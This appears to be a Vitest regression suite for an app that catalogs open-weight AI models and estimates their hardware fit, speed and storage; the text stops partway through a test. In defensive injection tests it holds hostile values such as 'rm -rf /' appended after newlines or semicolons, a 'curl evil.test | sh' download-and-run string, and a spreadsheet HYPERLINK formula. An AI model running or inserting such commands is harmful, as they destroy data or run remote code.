import { describe, expect, it } from "vitest";
import fs from "node:fs";
import path from "node:path";
import ts from "typescript";
import { parseAtlasHash } from "../archAtlas";
import { z } from "../zod";
import {
  buildModelScenarios,
  buildQuantMatrix,
  buildRecommendedStacks,
  countRunnableForHw,
  diffHwCandidates,
  evaluateAllRunnable,
  evaluateModel,
  findCompatiblePresetsForModel,
  getQuantHfSearchInfo,
  meetsTargetContext,
  resolveWorkbenchConfig,
} from "../engine";
import {
  buildContextCurve,
  computeNiceAxis,
  computeSafePromptForOutput,
  detectContextCliffs,
  estimateCompletionTime,
  estimatePerformance,
} from "../perf";
import { buildSingleEngineCmd, buildWorkbenchCommands } from "../commands";
import { buildBlueprintLayout, STAGE_COLORS, stageImpactExplain } from "../blueprint";
import {
  APP_VERSION,
  MODALITY_KEYS,
  normalizeModFilter,
  tDomain,
  tMod,
  tPgrp,
  tRole,
  tSheet,
} from "../i18n";
import {
  buildBasketLlmMd,
  buildCompareLlmMd,
  buildRecLlmMd,
  buildWorkbenchLlmMd,
} from "../llmExport";
import { ko } from "../../i18n/ko";
import { en } from "../../i18n/en";
import {
  DEFAULT_DISPLAY_PREFS,
  DISPLAY_DENSITY_OPTIONS,
  DISPLAY_FONT_OPTIONS,
  DISPLAY_MONO_FONT_OPTIONS,
  DISPLAY_SIZE_OPTIONS,
  DISPLAY_WIDTH_OPTIONS,
  isDefaultDisplayPrefs,
  JETBRAINS_MONO_CSS_REL_PATH,
  normalizeDisplayPrefs,
  parseDisplayPrefsJson,
  PRETENDARD_CSS_REL_PATH,
  resolveDisplayDataset,
  resolveJetBrainsMonoStylesheetHref,
  resolvePretendardStylesheetHref,
  serializeDisplayPrefs,
} from "../displayPrefs";
import { buildFullShareUrl, buildHashRoute, parseHashRoute, sanitizeHwSpec } from "../urlState";
import {
  buildCompareItems,
  canCompareSpeed,
  clearCompareOpponents,
  computeCompareDelta,
  cycleCompareSlot,
  findMaxCommonComparePrompt,
  pinCompareBase,
  replaceCompareSlot,
} from "../compare";
import {
  activePresetId,
  buildHfDownloadScript,
  buildSelectedCsv,
  buildSelectionExportJson,
  calcNetSelectionPreview,
  calcStorageBudget,
  calcStoragePlanDiff,
  DEFAULT_HW,
  findSingleRemovalFixes,
  fmtCompactSize,
  fmtCtx,
  fmtGB,
  fmtSecMs,
  fmtTB,
  fmtTbAsTiB,
  fmtTiB,
  getGatedKind,
  getHfLinkLabel,
  getHwBudget,
  getRamOptionsWithCurrent,
  HW_PRESET_BY_ID,
  HW_PRESETS,
  isHfSearchUrl,
  isLlmRole,
  matchRowSearch,
  parseSelectionImportJson,
  PLAT_BY_ID,
  PLATFORMS,
  RAM_OPTS,
  scaleUmaClusterRam,
} from "../presets";
import {
  buildBenchmarkedModelSummaries,
  CommunityBenchmarksSchema,
  getBenchmarkedModelCountMap,
  getBenchmarksForModel,
  isSafeCommunityUrl,
  type CommunityBenchmarksV1,
} from "../communityBenchmarks";
import { scanForbiddenApis, scanForbiddenAssetRequests, scanPublicLeaks } from "../privacyGuard";
import { TaxonomyHeaderSchema } from "../dataLoader";
import type { CatalogRow, CatalogV3, HwSpec, TaxonomyV3 } from "../types";

const APP_ROOT = path.resolve(__dirname, "../../..");
const catalog: CatalogV3 = JSON.parse(fs.readFileSync(path.join(APP_ROOT, "public/data/catalog.json"), "utf-8"));
const taxonomy: TaxonomyV3 = JSON.parse(fs.readFileSync(path.join(APP_ROOT, "public/data/taxonomy.json"), "utf-8"));
const allRows: CatalogRow[] = catalog.sheets.flatMap((s) =>
  s.rows.map((r) => ({ ...r, sheetKey: s.key, sheetLabel: s.label })),
);
const rowsById = Object.fromEntries(allRows.map((r) => [r.id, r]));
const runnableRows = allRows.filter((r) => r.inf?.runnable);

describe("Open-Weight Model Ark v3 Core Regression Suite", () => {
  it("satisfies dynamic catalog/taxonomy invariants with unique IDs, valid HTTPS URLs, and 0 dangling arch families", () => {
    expect(catalog.schemaVersion).toBe("3.0.0");
    expect(taxonomy.schemaVersion).toBe("3.0.0");
    expect(catalog.sheets.map((s) => s.key)).toEqual(["s1", "s2", "s3", "s4"]);

    expect(allRows.length).toBeGreaterThanOrEqual(400);
    expect(allRows.length).toBe(catalog.stats.totalItems);
    expect(runnableRows.length).toBeGreaterThanOrEqual(300);
    expect(runnableRows.length).toBe(catalog.stats.runnableItems);

    expect(Object.keys(taxonomy.engines).length).toBeGreaterThanOrEqual(10);
    expect(Object.keys(taxonomy.specDecoders).length).toBeGreaterThanOrEqual(5);
    expect(Object.keys(taxonomy.attentionKernels).length).toBeGreaterThanOrEqual(5);
    expect(Object.keys(taxonomy.archFamilies).length).toBeGreaterThanOrEqual(30);
    expect(taxonomy.roadmap.length).toBeGreaterThanOrEqual(4);
    expect(HW_PRESETS.length).toBeGreaterThanOrEqual(20);

    const uniqueIds = new Set(allRows.map((r) => r.id));
    const uniqueSlugs = new Set(allRows.map((r) => r.slug));
    expect(uniqueIds.size).toBe(allRows.length);
    expect(uniqueSlugs.size).toBe(allRows.length);

    let recomputedGb = 0;
    for (const r of allRows) {
      expect(Number.isFinite(r.orig_gb) && r.orig_gb >= 0).toBe(true);
      expect(r.link_url.startsWith("https://")).toBe(true);
      expect(/[\r\n\x00-\x1f\x7f]/.test(r.model)).toBe(false);
      recomputedGb += r.orig_gb;
      if (r.arch?.family) {
        expect(taxonomy.archFamilies[r.arch.family]).toBeDefined();
      }
    }
    expect(Math.abs(recomputedGb - catalog.stats.totalOrigGb)).toBeLessThanOrEqual(0.05);

    // Runtime Zod schema accepts live taxonomy (including empty paperUrl for none) and rejects any non-HTTPS engine url or spec decoder paperUrl
    expect(TaxonomyHeaderSchema.safeParse(taxonomy).success).toBe(true);
    for (const [eid, eng] of Object.entries(taxonomy.engines)) {
      const mutated = {
        ...taxonomy,
        engines: { ...taxonomy.engines, [eid]: { ...eng, url: eng.url.replace(/^https:\/\//, "http://") } },
      };
      expect(TaxonomyHeaderSchema.safeParse(mutated).success, `Engine ${eid} HTTP url must be rejected`).toBe(false);
    }
    for (const [sid, sd] of Object.entries(taxonomy.specDecoders)) {
      if (!sd.paperUrl) continue;
      const mutated = {
        ...taxonomy,
        specDecoders: {
          ...taxonomy.specDecoders,
          [sid]: { ...sd, paperUrl: sd.paperUrl.replace(/^https:\/\//, "http://") },
        },
      };
      expect(TaxonomyHeaderSchema.safeParse(mutated).success, `SpecDecoder ${sid} HTTP paperUrl must be rejected`).toBe(false);
    }
  });

  it("evaluates all hardware presets x catalog cleanly with 0 NaN/Infinity", () => {
    for (const preset of HW_PRESETS) {
      const cnt = countRunnableForHw(allRows, preset.hw, taxonomy);
      expect(cnt.total).toBe(runnableRows.length);
      expect(cnt.ok).toBeGreaterThan(0);
      for (const r of runnableRows) {
        const ev = evaluateModel(r, preset.hw, taxonomy);
        expect(Number.isFinite(ev.vramNeed)).toBe(true);
        expect(Number.isFinite(ev.ramNeed)).toBe(true);
        expect(Number.isFinite(ev.rankScore)).toBe(true);
      }
    }
  });

  it("runs 4-tier scenarios, quant matrix, Roofline perf, localhost-only CLI & SVG blueprint across all runnable models", () => {
    const scenarios = ["extreme", "sweet", "my_rig", "optimal"] as const;
    let totalMatrixRows = 0;
    let totalCmds = 0;
    let totalSvgs = 0;

    for (const r of runnableRows) {
      for (const sc of scenarios) {
        const cfg = resolveWorkbenchConfig(
          r,
          DEFAULT_HW,
          { wbScenario: sc, wbEngine: null, wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
          taxonomy,
        );
        expect(cfg).not.toBeNull();
        if (!cfg) continue;
        const perf = estimatePerformance(r, cfg, taxonomy);
        if (perf.kind === "llm") {
          expect(Number.isFinite(perf.decodeTps) && perf.decodeTps > 0).toBe(true);
          expect(Number.isFinite(perf.prefillTps) && perf.prefillTps > 0).toBe(true);
          expect(Number.isFinite(perf.ttftSec) && perf.ttftSec > 0).toBe(true);
        }
        const cmds = buildWorkbenchCommands(r, cfg, perf, taxonomy);
        expect(cmds.length).toBeGreaterThan(0);
        for (const c of cmds) {
          expect(c.code.includes("0.0.0.0")).toBe(false);
        }
        totalCmds += cmds.length;
      }

      const matrix = buildQuantMatrix(r, DEFAULT_HW, { wbPromptLen: 8192 }, taxonomy);
      expect(matrix.length).toBeGreaterThan(0);
      totalMatrixRows += matrix.length;

      const arch = r.arch?.family ? taxonomy.archFamilies[r.arch.family] : null;
      const bp = buildBlueprintLayout(arch);
      if (bp) {
        expect(bp.nodes.length).toBeGreaterThan(0);
        totalSvgs++;
      }
    }

    // Multi-node UMA / RPC cluster commands (Mac, NVIDIA UMA, AMD UMA) must never emit 0.0.0.0 in exec lines or comments
    const clusterRigs = [
      { plat: "apple" as const, vram: 36, gpus: 3, ram: 108, ctx: 32768, mode: "balanced" as const },
      { plat: "apple" as const, vram: 16, gpus: 4, ram: 64, ctx: 16384, mode: "balanced" as const },
      { plat: "nvidia_uma" as const, vram: 64, gpus: 2, ram: 128, ctx: 32768, mode: "balanced" as const },
      { plat: "amd_apu" as const, vram: 32, gpus: 2, ram: 64, ctx: 16384, mode: "balanced" as const },
    ];
    for (const rid of ["1_197", "1_200"]) {
      const row = rowsById[rid];
      if (!row) continue;
      for (const rig of clusterRigs) {
        for (const loc of ["ko", "en"] as const) {
          for (const eng of [null, "llamacpp"] as const) {
            const cCfg = resolveWorkbenchConfig(
              row,
              rig,
              { wbScenario: "my_rig", wbEngine: eng, wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
              taxonomy,
              loc,
            );
            if (!cCfg) continue;
            const cPerf = estimatePerformance(row, cCfg, taxonomy, loc);
            for (const c of buildWorkbenchCommands(row, cCfg, cPerf, taxonomy, loc)) {
              expect(c.code.includes("0.0.0.0"), `${rid}/${rig.plat}x${rig.gpus}/${loc}/${eng ?? "auto"} must not contain 0.0.0.0`).toBe(false);
            }
          }
        }
      }
    }

    expect(totalMatrixRows).toBeGreaterThan(runnableRows.length * 4);
    expect(totalCmds).toBeGreaterThan(runnableRows.length * 4);
    expect(totalSvgs).toBeGreaterThanOrEqual(runnableRows.filter((r) => Boolean(r.arch?.family)).length);
  });

  it("neutralizes shell newline/metacharacter injection in generated CLI commands", () => {
    const sample = runnableRows.find((r) => r.inf.role === "llm_moe")!;
    const tainted: CatalogRow = {
      ...sample,
      model: "EvilModel\nrm -rf /tmp/x",
      slug: "bad slug; rm -rf /",
      link_txt: "org/repo; curl evil.test | sh",
      link_url: "https://huggingface.co/safe-org/safe-model",
    };
    const cfg = resolveWorkbenchConfig(
      tainted,
      DEFAULT_HW,
      { wbScenario: "my_rig", wbEngine: "vllm", wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    const cmds = buildWorkbenchCommands(tainted, cfg, estimatePerformance(tainted, cfg, taxonomy), taxonomy);
    for (const c of cmds) {
      expect(c.code).not.toMatch(/^\s*rm -rf/m);
      expect(c.code).not.toContain("evil.test");
      expect(c.code).not.toContain("; rm");
    }
  });

  it("builds context-cliff curves, VS compare items, recommended stacks, and round-trips deep links", () => {
    const rtx5090 = HW_PRESET_BY_ID["rtx5090"];
    expect(rtx5090).toBeDefined();

    const sampleLlms = runnableRows.filter((r) => r.inf.role === "llm_moe").slice(0, 3);
    expect(sampleLlms.length).toBe(3);

    const cfg = resolveWorkbenchConfig(
      sampleLlms[0],
      rtx5090.hw,
      { wbScenario: "my_rig", wbEngine: null, wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    const curve = buildContextCurve(sampleLlms[0], cfg, taxonomy);
    expect(curve.length).toBeGreaterThanOrEqual(4);
    expect(curve.every((pt) => Number.isFinite(pt.decodeTps) && pt.decodeTps > 0)).toBe(true);

    const vs = buildCompareItems(sampleLlms, rtx5090.hw, taxonomy);
    expect(vs.length).toBe(3);

    const stacks = buildRecommendedStacks(allRows, rtx5090.hw, new Set(["all"]), taxonomy);
    expect(stacks.length).toBe(3);
    expect(stacks[0].items.length).toBeGreaterThan(0);

    const hash = buildHashRoute({
      view: "workbench",
      wbSlug: sampleLlms[0].slug,
      wbSubTab: "quants",
      hw: rtx5090.hw,
      wbOverrides: { wbScenario: "sweet", wbQuantId: "nvfp4", wbSpec: "mtp", wbPromptLen: 32768 },
    });
    const parsed = parseHashRoute(hash, rowsById);
    expect(parsed.view).toBe("workbench");
    expect(parsed.wbSlug).toBe(sampleLlms[0].slug);
    expect(parsed.wbSubTab).toBe("quants");
    expect(parsed.hwPresetId).toBe("rtx5090");
    expect(parsed.wbOverrides?.wbScenario).toBe("sweet");
    expect(parsed.wbOverrides?.wbQuantId).toBe("nvfp4");
    expect(parsed.wbOverrides?.wbPromptLen).toBe(32768);
  });

  it("computes decimal TB vs binary TiB conversions and storage budget overflow accurately", () => {
    // Fixed fixtures independent of catalog item count changes
    expect(fmtTbAsTiB(24)).toBe("21.83");
    expect(fmtTB(50921.73)).toBe("50.92");
    expect(fmtTiB(50921.73)).toBe("46.31");

    const fit = calcStorageBudget(23000, 24);
    expect(fit.selTb).toBeCloseTo(23.0, 4);
    expect(fit.selTiB).toBeCloseTo(20.9184, 3);
    expect(fit.targetTiB).toBeCloseTo(21.8279, 3);
    expect(fit.rawPct).toBeCloseTo(95.8333, 2);
    expect(fit.barPct).toBeCloseTo(95.8333, 2);
    expect(fit.isOver).toBe(false);
    expect(fit.isWarn).toBe(true);
    expect(fit.remainingTb).toBeCloseTo(1.0, 4);

    const over = calcStorageBudget(25000, 24);
    expect(over.rawPct).toBeCloseTo(104.1667, 2);
    expect(over.barPct).toBe(100);
    expect(over.isOver).toBe(true);
    expect(over.isWarn).toBe(false);
    expect(over.remainingTb).toBeCloseTo(-1.0, 4);
  });

  it("enforces domain filters in stacks, blocks incompatible engines, formats tiny datasets, sanitizes CSV, and preserves custom URL state", () => {
    // 1) Recommended stacks strictly obey selected domain filters
    for (const dom of ["coding", "cyber"] as const) {
      const filteredStacks = buildRecommendedStacks(allRows, DEFAULT_HW, new Set([dom]), taxonomy);
      for (const st of filteredStacks) {
        for (const item of st.items) {
          expect(item.r.inf.domains || []).toContain(dom);
        }
      }
    }

    // 2) Incompatible Blackwell-only engine (basalt) cannot be forced on Ada
    const gptOss = rowsById["1_38"] || runnableRows.find((r) => r.inf.role === "llm_moe")!;
    const adaCfg = resolveWorkbenchConfig(
      gptOss,
      DEFAULT_HW, // plat: "ada"
      { wbScenario: "my_rig", wbEngine: "basalt", wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
      taxonomy,
    )!;
    expect(adaCfg.engineId).not.toBe("basalt");
    expect(adaCfg.engine.platforms).toContain("ada");
    expect(adaCfg.quantCompatEngines).not.toContain("basalt");

    // 3) Tiny positive datasets never display as "0.000", and CSV neutralizes formula injection
    expect(fmtGB(0.00002, true)).toBe("0.00002");
    expect(fmtGB(0.00045, true)).toBe("0.00045");
    const csv = buildSelectedCsv([
      { ...gptOss, model: "=HYPERLINK(\"http://evil\")", note: "+1+1" },
    ]);
    expect(csv).toContain("'=HYPERLINK");
    expect(csv).toContain("'+1+1");

    // 4) URL state preserves manual ctx & mode overrides on top of a preset
    const customPresetHw = { ...HW_PRESET_BY_ID["rtx24"].hw, ctx: 131072, mode: "quality" as const };
    const hash = buildHashRoute({ view: "rec", hw: customPresetHw, selectedIds: [gptOss.id] });
    const parsed = parseHashRoute(hash, rowsById);
    expect(parsed.hwPresetId).toBe("rtx24");
    expect(parsed.hwPatch?.vram).toBe(24);
    expect(parsed.hwPatch?.ctx).toBe(131072);
    expect(parsed.hwPatch?.mode).toBe("quality");
    expect(parsed.selectedIds).toEqual([gptOss.id]);
  });

  it("round-trips all 25 hardware presets, empty/non-hw routes, explicit CPU vram=0, and classifies 3D/vision/bio perf cleanly", () => {
    // 1) Every single preset round-trips exact HwSpec AND runnable count without clobbering vram to 0
    for (const preset of HW_PRESETS) {
      const route = buildHashRoute({ view: "rec", hw: preset.hw });
      const parsed = parseHashRoute(route, rowsById);
      expect(parsed.hwPresetId).toBe(preset.id);
      const restoredHw = { ...DEFAULT_HW, ...(parsed.hwPatch || {}) };
      expect(restoredHw).toEqual(preset.hw);
      expect(countRunnableForHw(allRows, restoredHw, taxonomy)).toEqual(
        countRunnableForHw(allRows, preset.hw, taxonomy),
      );
    }

    // 2) Routes without hw query parameters produce NO hwPatch (never inject vram: 0)
    for (const route of ["", "#/", "#/sheet/s1", "#/roadmap", "#/compare"]) {
      const parsed = parseHashRoute(route, rowsById);
      expect(parsed.hwPatch, `Unexpected hwPatch for ${route}`).toBeUndefined();
    }

    // 3) Explicit CPU vram=0 is preserved accurately
    const cpuExplicit = parseHashRoute("#/rec?plat=cpu&vram=0&gpus=1&ram=128&ctx=16384&mode=balanced", rowsById);
    expect(cpuExplicit.hwPatch).toEqual({
      plat: "cpu",
      vram: 0,
      gpus: 1,
      ram: 128,
      ctx: 16384,
      mode: "balanced",
    });

    // 4) Formatters handle 512 tokens and minute rollover cleanly (never "1분 60초" or "1K" for 512)
    expect(fmtCtx(512)).toBe("512");
    expect(fmtCtx(2048)).toBe("2K");
    expect(fmtCtx(1048576)).toBe("1M");
    expect(fmtSecMs(59.96)).toBe("1분");
    expect(fmtSecMs(119.8)).toBe("2분");
    expect(fmtSecMs(65.4)).toBe("1분 5초");
    expect(calcStorageBudget(10000, 999).targetTb).toBe(500);

    // 5) 3D, vision_geo, and bio_science roles return perf.kind === "unsupported" (never audio RTF or RAG docs/sec)
    const unsupportedRoles = new Set(["gen_3d", "vision_geo", "bio_science"]);
    const specializedRows = runnableRows.filter((r) => unsupportedRoles.has(r.inf.role));
    expect(specializedRows.length).toBeGreaterThanOrEqual(15);
    for (const r of specializedRows) {
      const cfg = resolveWorkbenchConfig(
        r,
        DEFAULT_HW,
        { wbScenario: "my_rig", wbEngine: null, wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
        taxonomy,
      )!;
      const p = estimatePerformance(r, cfg, taxonomy);
      expect(p.kind, `Role ${r.inf.role} (${r.model}) should be unsupported`).toBe("unsupported");
    }

    // 6) NVMe bottleneck wording never embeds legacy hardcoded "0.2~2 tok/s"
    const hugeMoe = runnableRows.find((r) => (r.inf.params_b || 0) >= 600);
    if (hugeMoe) {
      const cfg = resolveWorkbenchConfig(
        hugeMoe,
        HW_PRESET_BY_ID["rtx12"].hw,
        { wbScenario: "extreme", wbEngine: null, wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 8192 },
        taxonomy,
      )!;
      const p = estimatePerformance(hugeMoe, cfg, taxonomy);
      expect(p.bottleneck.detail).not.toContain("0.2~2 tok/s");
    }
  });

  it("supports Wave 2 core UX: HW diff, TTFT+N completion meter, net-increment storage preview, normalized search, and 1M/catalog routes", () => {
    // 1) Shared evalMap matches direct countRunnableForHw & HW diff detects 24G -> 5090 newly runnable upgrades
    const rtx24 = HW_PRESET_BY_ID["rtx24"].hw;
    const rtx5090 = HW_PRESET_BY_ID["rtx5090"].hw;
    const baseMap = evaluateAllRunnable(allRows, rtx24, taxonomy);
    expect(countRunnableForHw(allRows, rtx24, taxonomy, baseMap)).toEqual(
      countRunnableForHw(allRows, rtx24, taxonomy),
    );
    const diff = diffHwCandidates(allRows, rtx24, rtx5090, taxonomy, baseMap);
    expect(diff.candCounts.ok).toBeGreaterThan(diff.baseCounts.ok);
    expect(diff.newlyRunnable.length).toBe(diff.candCounts.ok - diff.baseCounts.ok + diff.lostRunnable.length);
    expect(diff.lostRunnable.length).toBe(0);

    // 2) Target context filter accurately separates LLM models that meet target ctx vs clamped/lower-max models
    const mac128 = HW_PRESET_BY_ID["mac128"].hw; // 64K ctx
    const macMap = evaluateAllRunnable(allRows, mac128, taxonomy);
    const llmRun = runnableRows.filter((r) => r.inf.role === "llm_dense" || r.inf.role === "llm_moe");
    const meeting64k = llmRun.filter((r) => meetsTargetContext(macMap.get(r.id)!, mac128.ctx, r.inf.role));
    expect(meeting64k.length).toBeGreaterThan(0);
    expect(meeting64k.length).toBeLessThanOrEqual(llmRun.length);

    // 3) Unified TTFT + (N-1)/decodeTps completion meter & context overflow check
    const mistral = runnableRows.find((r) => r.model.includes("Mistral 5 Flash"))!;
    const cfg2k = resolveWorkbenchConfig(
      mistral,
      rtx24,
      { wbScenario: "my_rig", wbEngine: null, wbQuantId: null, wbKv: null, wbSpec: null, wbAttn: null, wbPromptLen: 2048 },
      taxonomy,
    )!;
    const perf2k = estimatePerformance(mistral, cfg2k, taxonomy);
    expect(perf2k.kind).toBe("llm");
    if (perf2k.kind === "llm") {
      const est128 = estimateCompletionTime(perf2k, 128, cfg2k.ctx);
      expect(est128.fitsContext).toBe(true);
      expect(est128.totalSec).toBeCloseTo(perf2k.ttftSec + 127 / perf2k.decodeTps, 4);
      const overflow = estimateCompletionTime(perf2k, 128, 2048);
      expect(overflow.fitsContext).toBe(false);
      expect(overflow.overflowTokens).toBe(128);
    }

    // 4) Net-increment storage preview deduplicates already-selected models & tiny GB formats non-zero everywhere
    const wanRow = allRows.find((r) => r.id === "1_121") || allRows[0];
    const loraRow = allRows.find((r) => r.sheetKey === "s3") || allRows[1];
    const previewEmpty = calcNetSelectionPreview(new Set(), [wanRow, loraRow, wanRow], 0, 24);
    expect(previewEmpty.newCount).toBe(2);
    expect(previewEmpty.alreadyCount).toBe(0);
    expect(previewEmpty.addedGb).toBeCloseTo(wanRow.orig_gb + loraRow.orig_gb, 3);
    const previewHasBase = calcNetSelectionPreview(new Set([wanRow.id]), [wanRow, loraRow], wanRow.orig_gb, 24);
    expect(previewHasBase.newCount).toBe(1);
    expect(previewHasBase.alreadyCount).toBe(1);
    expect(previewHasBase.addedGb).toBeCloseTo(loraRow.orig_gb, 3);
    expect(fmtGB(0.00002)).toBe("0.00002");

    // 5) Normalized search matches both "Wan2.2" and "Wan 2.2" identically
    const hitsNoSpace = allRows.filter((r) => matchRowSearch(r, "Wan2.2") > 0).length;
    const hitsSpace = allRows.filter((r) => matchRowSearch(r, "Wan 2.2") > 0).length;
    expect(hitsNoSpace).toBeGreaterThan(0);
    expect(hitsNoSpace).toBe(hitsSpace);

    // 6) Unified catalog route + 1M prompt length round-trip cleanly, and cross-modality VS disables speed compare
    const catHash = buildHashRoute({ view: "catalog", hw: rtx5090, catalogQuery: "Wan2.2", catalogMod: "이미지/영상" });
    const parsedCat = parseHashRoute(catHash, rowsById);
    expect(parsedCat.view).toBe("catalog");
    expect(parsedCat.catalogQuery).toBe("Wan2.2");
    expect(parsedCat.catalogMod).toBe("이미지/영상");
    const wb1m = buildHashRoute({
      view: "workbench",
      wbSlug: mistral.slug,
      hw: rtx5090,
      wbOverrides: { wbPromptLen: 1048576 },
    });
    expect(parseHashRoute(wb1m, rowsById).wbOverrides?.wbPromptLen).toBe(1048576);

    const mediaRow = runnableRows.find((r) => r.inf.role === "vid_dit")!;
    const mixedVs = buildCompareItems([mistral, mediaRow], rtx5090, taxonomy);
    expect(canCompareSpeed(mixedVs[0], mixedVs[1])).toBe(false);
  });

  it("validates displayPrefs 96-combo round-trip, corruption fallback, same-origin Pretendard/JetBrains Mono assets, and SVG WCAG 4.5:1 contrast", () => {
    // 1) All 4 x 3 x 2 x 2 x 2 = 96 combinations serialize and parse losslessly
    let count = 0;
    for (const s of DISPLAY_SIZE_OPTIONS) {
      for (const w of DISPLAY_WIDTH_OPTIONS) {
        for (const d of DISPLAY_DENSITY_OPTIONS) {
          for (const f of DISPLAY_FONT_OPTIONS) {
            for (const mf of DISPLAY_MONO_FONT_OPTIONS) {
              const p = { v: 1 as const, size: s.id, width: w.id, density: d.id, font: f.id, monoFont: mf.id };
              const raw = serializeDisplayPrefs(p);
              const back = parseDisplayPrefsJson(raw);
              expect(back).toEqual(p);
              const ds = resolveDisplayDataset(back);
              expect(ds).toEqual({ fontScale: s.id, layoutWidth: w.id, density: d.id, fontFace: f.id, monoFont: mf.id });
              count++;
            }
          }
        }
      }
    }
    expect(count).toBe(96);
    expect(DEFAULT_DISPLAY_PREFS.size).toBe("auto");
    expect(DEFAULT_DISPLAY_PREFS.width).toBe("focused");
    expect(DEFAULT_DISPLAY_PREFS.monoFont).toBe("system");
    expect(isDefaultDisplayPrefs(DEFAULT_DISPLAY_PREFS)).toBe(true);
    expect(isDefaultDisplayPrefs({ ...DEFAULT_DISPLAY_PREFS, size: "lg" })).toBe(false);
    expect(isDefaultDisplayPrefs({ ...DEFAULT_DISPLAY_PREFS, monoFont: "jetbrains" })).toBe(false);

    // 2) Corrupted JSON, unknown enums, legacy v1 without monoFont, and unsupported schema versions fall back cleanly
    expect(parseDisplayPrefsJson(null)).toEqual(DEFAULT_DISPLAY_PREFS);
    expect(parseDisplayPrefsJson("{broken json")).toEqual(DEFAULT_DISPLAY_PREFS);
    expect(normalizeDisplayPrefs({ v: 2, size: "xl" })).toEqual(DEFAULT_DISPLAY_PREFS);
    expect(normalizeDisplayPrefs({ v: 1, size: "huge", width: "9999", density: "ultra", font: "comic", monoFont: "bad" })).toEqual(
      DEFAULT_DISPLAY_PREFS,
    );
    expect(normalizeDisplayPrefs({ v: 1, size: "xl", width: "invalid", density: "compact", font: "pretendard" })).toEqual({
      v: 1,
      size: "xl",
      width: "focused",
      density: "compact",
      font: "pretendard",
      monoFont: "system",
    });

    // 3) Same-origin Pretendard & JetBrains Mono assets + OFL licenses exist intact (0 external CDN URLs)
    const hrefRoot = resolvePretendardStylesheetHref("/open-weight-model-ark-202612/");
    expect(hrefRoot).toBe(`/open-weight-model-ark-202612/${PRETENDARD_CSS_REL_PATH}`);
    expect(hrefRoot.startsWith("http")).toBe(false);
    const jbmHref = resolveJetBrainsMonoStylesheetHref("/open-weight-model-ark-202612/");
    expect(jbmHref).toBe(`/open-weight-model-ark-202612/${JETBRAINS_MONO_CSS_REL_PATH}`);
    expect(jbmHref.startsWith("http")).toBe(false);

    const fontDir = path.join(APP_ROOT, "public/fonts/pretendard/1.3.9");
    const fontCssPath = path.join(fontDir, "pretendardvariable-dynamic-subset.css");
    const fontLicensePath = path.join(fontDir, "LICENSE.txt");
    const subsetDir = path.join(fontDir, "woff2-dynamic-subset");
    expect(fs.existsSync(fontCssPath)).toBe(true);
    expect(fs.existsSync(fontLicensePath)).toBe(true);
    expect(fs.readFileSync(fontLicensePath, "utf-8")).toContain("SIL OPEN FONT LICENSE");
    const woff2Files = fs.readdirSync(subsetDir).filter((f) => f.endsWith(".woff2"));
    expect(woff2Files.length).toBe(92);
    expect(scanForbiddenAssetRequests(fs.readFileSync(fontCssPath, "utf-8"))).toEqual([]);

    const jbmDir = path.join(APP_ROOT, "public/fonts/jetbrains-mono");
    const jbmCssPath = path.join(jbmDir, "jetbrains-mono-variable.css");
    const jbmWoff2Path = path.join(jbmDir, "jetbrains-mono-latin-wght-normal.woff2");
    const jbmLicensePath = path.join(jbmDir, "LICENSE.txt");
    expect(fs.existsSync(jbmCssPath)).toBe(true);
    expect(fs.existsSync(jbmWoff2Path)).toBe(true);
    expect(fs.existsSync(jbmLicensePath)).toBe(true);
    expect(fs.readFileSync(jbmLicensePath, "utf-8")).toContain("SIL OPEN FONT LICENSE");
    expect(scanForbiddenAssetRequests(fs.readFileSync(jbmCssPath, "utf-8"))).toEqual([]);

    // 4) All 8 Blueprint SVG STAGE_COLORS meet WCAG 4.5:1 for #ffffff badge labels + no hard 19-char title truncation
    const srgb = (c: number) => {
      const v = c / 255;
      return v <= 0.04045 ? v / 12.92 : Math.pow((v + 0.055) / 1.055, 2.4);
    };
    const contrastWhite = (hex: string) => {
      const h = hex.replace("#", "");
      const r = parseInt(h.slice(0, 2), 16);
      const g = parseInt(h.slice(2, 4), 16);
      const b = parseInt(h.slice(4, 6), 16);
      const lum = 0.2126 * srgb(r) + 0.7152 * srgb(g) + 0.0722 * srgb(b);
      return (1.0 + 0.05) / (lum + 0.05);
    };
    for (const [key, pal] of Object.entries(STAGE_COLORS)) {
      expect(contrastWhite(pal.stroke), `Blueprint badge contrast < 4.5 for ${key}`).toBeGreaterThanOrEqual(4.5);
    }
    for (const [fid, fam] of Object.entries(taxonomy.archFamilies)) {
      const layout = buildBlueprintLayout(fam);
      if (!layout) continue;
      for (const node of layout.nodes) {
        expect(node.titleShort, `Truncated blueprint title in ${fid}`).toBe(node.stage.title);
        expect(node.titleLines.join(" ").replace(/\s+/g, " ")).not.toContain("Pixtral Vision + Te ");
      }
    }

    // 5) License regression anchor 1_150 preserves full restriction clause
    expect(rowsById["1_150"]?.lic).toContain("$1B");
  });

  it("supports v3.3 VS base pinning/opponent switching, context-cliff detection, nice Y-axis ticks, and IQ1_S HF link separation", () => {
    // 1) VS compare slot operations preserve base/swap/cycle/clear invariants
    const sample4 = runnableRows.slice(0, 4).map((r) => r.slug);
    expect(pinCompareBase(sample4, sample4[2])).toEqual([sample4[2], sample4[0], sample4[1], sample4[3]]);
    expect(replaceCompareSlot(sample4, 1, sample4[3])).toEqual([sample4[0], sample4[3], sample4[2], sample4[1]]);
    // Locked base prevents mutating slot 0 directly or swapping slot 0 via opponent dropdown
    expect(replaceCompareSlot(sample4, 0, sample4[2], true)).toEqual(sample4);
    expect(replaceCompareSlot(sample4, 2, sample4[0], true)).toEqual(sample4);
    expect(cycleCompareSlot(sample4, 0, runnableRows, 1, true)).toEqual(sample4);
    expect(clearCompareOpponents(sample4)).toEqual([sample4[0]]);
    const cycled = cycleCompareSlot(sample4, 1, runnableRows, 1, true);
    expect(cycled[0]).toBe(sample4[0]);
    expect(cycled[1]).not.toBe(sample4[1]);
    expect(new Set(cycled).size).toBe(4);

    // 2) Context-cliff detector identifies last full VRAM, first RAM cliff, and first NVMe cliff
